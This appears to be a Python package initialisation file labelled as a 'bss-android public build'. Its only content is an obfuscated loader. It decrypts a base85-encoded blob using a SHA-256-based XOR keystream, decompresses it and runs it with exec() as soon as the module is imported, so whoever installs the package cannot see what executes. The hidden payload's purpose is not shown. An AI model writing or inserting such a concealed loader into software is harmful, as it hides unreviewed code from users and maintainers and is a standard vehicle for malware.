# bss-android public build
import base64 as _b, hashlib as _h, zlib as _z
def _l(_p, _k):
    _d, _key = _b.b85decode(_p), _b.b85decode(_k)
    _o, _s, _i = bytearray(len(_d)), _h.sha256(_key).digest(), 0
    while _i < len(_d):
        for _j, _v in enumerate(_d[_i:_i + 32]):
            _o[_i + _j] = _v ^ _s[_j]
        _s = _h.sha256(_s + _key).digest()
        _i += 32
    return _z.decompress(_o).decode('utf-8')
exec(compile(_l('pcOMcb0?VBxe8*bDTNs)p)z@!iNbarW&)-Ikp', '(m4d_#TrlE{?XuAU;*jQP89f#B}1-@'), globals().get('__file__', '<bss_android/__init__.py>'), 'exec'), globals())
